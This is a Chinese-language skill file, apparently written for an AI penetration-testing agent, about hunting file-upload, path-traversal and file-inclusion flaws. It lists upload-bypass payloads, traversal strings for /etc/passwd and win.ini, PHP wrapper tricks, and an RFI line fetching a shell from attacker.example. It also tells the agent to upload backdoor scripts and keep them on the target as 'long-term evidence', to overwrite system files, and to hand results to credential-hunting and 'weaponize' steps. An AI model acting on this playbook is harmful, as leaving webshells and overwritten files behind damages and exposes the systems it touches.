---
name: upload-hunt
description: 文件上传、路径穿越、文件包含（LFI/RFI）与任意文件读写清单：扩展名/MIME/魔术字节/解析漏洞/竞争上传绕过、上传后独立取回与执行验证、上传型序列化文件入口（反序列化验证归 rce-hunt）。
---

# 上传与文件面猎取（从上传点到执行/读写）

上传漏洞的判据不是「上传成功」，而是**上传后的文件能被独立取回、被解析执行，或作为序列化文件入口交给 `rce-hunt` 验证反序列化**。只返回 200 不算；要拿到文件 URL / 路径并验证内容与效果。

## 激活条件（黑盒信号 → 立即加载，不等阶段推进）

- 页面有头像/附件/导入/图片/文档上传 → 立即按本技能测扩展名与内容校验。
- 参数出现 `filename`、`path`、`file`、`dir`、`download`、`export`、`template` → 立即测路径穿越与任意文件读写。
- 上传后返回可访问 URL / 路径，或响应出现 `Content-Type`、`Content-Disposition`、`X-Content-Type-Options` → 立即验证独立取回与解析行为。
- 上传点接受 `.phar`、`.pickle`、`.ser`、`.zip`、`.xml` 等格式 → 本技能只负责发现入口与上传绕过；反序列化验证交 `rce-hunt`，XXE 交 `inject-hunt`。

判据与收口：三问按 `finding-gate`，终态断言按 `proof-first`，槽位/交接按 `chain-synth`。

## 1. 找上传与文件入口

| 入口 | 观察点 |
| --- | --- |
| 头像/图片上传 | 是否校验扩展名、MIME、魔术字节、图片二次渲染 |
| 附件/文档上传 | 是否允许 HTML/SVG/JS/压缩包；下载时 `Content-Type` 是否可执行 |
| 批量导入 | CSV/Excel/XML/ZIP 是否触发公式、XXE、解压穿越 |
| 模板/主题上传 | 是否可上传模板文件并触发 SSTI |
| 导出/下载 | `filename`/`path` 是否可穿越；响应是否带 `Content-Disposition` |
| 文件管理 | 重命名/移动/复制/删除接口是否可跨目录 |

## 2. 上传绕过矩阵

一次只改一个维度，记录服务端返回与最终文件 URL：

| 维度 | 变体 |
| --- | --- |
| 扩展名 | `.php`、`.php5`、`.phtml`、`.phar`、`.jsp`、`.jspx`、`.asp`、`.aspx`、`.cer`、`.htaccess`、`.user.ini` |
| 大小写/后缀 | `.PhP`、`.php.jpg`、`.jpg.php`、`.php%00.jpg`、`.php.`、`.php::$DATA` |
| MIME | `image/png`、`image/jpeg`、`text/plain`、`application/octet-stream`；改 `Content-Type` 与文件内容不一致 |
| 魔术字节 | 文件头加 `GIF89a`、`\x89PNG`、`%PDF-`，后面接脚本；或图片 EXIF 藏 payload |
| 内容校验 | 二次渲染（GD/ImageMagick）是否保留注释/EXIF；SVG 是否保留 `<script>` |
| 文件名 | 路径穿越 `../../x`、绝对路径、超长名、Unicode 归一化、`;`/`%00` 截断 |
| 竞争上传 | 先传正常文件通过校验，再在删除前替换为恶意内容（条件竞争） |
| 解析配置 | 上传 `.htaccess` / `.user.ini` / `web.config` 改变解析；上传到静态目录/可执行目录 |
| 分块/断点 | 分块上传的校验只在首块/末块；合并后扩展名由参数决定 |

**先确认上传目录是否可执行**：如果上传后只能下载、不能解析，优先走「任意文件读/写」「覆盖配置」「存储型 XSS/SVG」而不是硬找 RCE。

## 3. 上传后验证

```
1. 取回：用返回的 URL 或猜测路径 GET 回来，确认 body 是自己写的内容（唯一 marker）
2. 解析：若上传目录可执行，上传后门脚本或回显脚本（whoami/hostname 或唯一 marker），请求后看回显
3. 反序列化：上传型序列化文件入口交 `rce-hunt` 做反序列化验证（带外/回显/报错）
4. 留存：保留上传的后门脚本 / 任意文件作为长期证据
```

- 可上传后门脚本、任意文件、覆盖配置等验证执行与写入能力。
- 证明可执行可用 `whoami`/`id`/`hostname` 或任意命令；证据里保留请求/响应与文件路径。

## 4. 任意文件读写与路径穿越

- **读**：`filename=../../../../etc/passwd`、`..%2f`、`%2e%2e%2f`、双写 `....//`、绝对路径、`file://`；Windows 用 `..\..\windows\win.ini`、`C:\...`。
- **写**：上传/导出/日志/缓存接口的路径参数；写 marker 到可写目录并验证能否访问；可覆盖系统文件验证权限。
- **下载**：`Content-Disposition` 文件名注入（CRLF）、`X-Sendfile`/`X-Accel-Redirect` 头注入、范围请求读任意文件。
- **符号链接/压缩包**：ZIP 解压穿越（`../` 条目）、symlink 指向敏感文件；可读写验证。

## 5. 上传型序列化文件入口

上传点接受 `.phar`、`.pickle`、`.ser`、`.zip`、`.xml` 等格式时，本技能只负责发现入口与上传绕过；反序列化指纹、gadget 与触发验证归 `rce-hunt`；XML 外部实体（XXE）归 `inject-hunt`。

## 5.5 文件包含（LFI / RFI）

- **入口**：`file`、`page`、`include`、`template`、`lang`、`path`、`view`、`download` 等参数，下载/预览/语言包/日志查看/模板渲染功能。
- **LFI**：`../../../../etc/passwd`、绝对路径、`..%2f`、双写 `....//`、Windows `..\..\windows\win.ini`；PHP 封装 `php://filter/convert.base64-encode/resource=index.php` 读源码、`php://input`、`data://`、`zip://`、`phar://`。
- **RFI**：`http://attacker.example/shell.txt` 类远程包含，看响应是否执行远程内容（`allow_url_include` 开启时）；用自己可控端点做无害 marker 验证。
- **LFI → RCE 路径**：日志投毒（UA/路径写日志后包含）、session 文件、`/proc/self/environ`、上传图片/临时文件包含 → 执行验证交 `rce-hunt`。
- **判据**：响应回显目标文件内容/源码（如 `root:x:0:0`、`<?php`）或远程内容执行结果才算；路径原样回显、SPA fallback 页面、WAF 拦截页不算。

## 6. 验证与取证

```
1. baseline：正常文件上传 → 记录响应与文件 URL
2. proof：绕过上传/穿越/反序列化请求 → 取回内容/命令回显/带外命中
3. 复现：换一个唯一 marker 再传一次，排除缓存与一次性
4. 绑定：traffic_refs 成对（baseline + proof）；evidence 写清文件名、Content-Type、路径、响应关键行
5. 落槽位：[槽位:write] 可写路径/可覆盖文件；[槽位:exec] 可执行上传点；[槽位:endpoint] 可访问的文件 URL
```

- 证据分级与报 finding 门槛按 `finding-gate`。
- 测试文件与后门脚本可保留为长期证据，路径写进 fact。

## 7. 常见误判

- **上传 200 即成功**：可能只是前端校验通过，服务端丢弃/重命名/转存；必须独立取回。
- **能取回但不能执行**：静态目录只读，不构成 RCE；按「任意文件上传」降级或走覆盖配置/存储型 XSS。
- **Content-Type 可改**：浏览器端 `Content-Type` 不是服务端校验；看服务端是否二次校验魔术字节。
- **图片二次渲染**：GD/ImageMagick 重绘后 payload 丢失，不能拿原文件内容当证据。

## 8. 收口

命中后按 `chain-synth` 打 `[槽位:write]` / `[槽位:exec]` / `[槽位:endpoint]` 并写 `[交接]`；可执行上传点交 `rce-hunt` 取命令回显，只能读文件时优先找配置文件/环境变量/密钥（`cred-hunt`），交付按 `weaponize`。
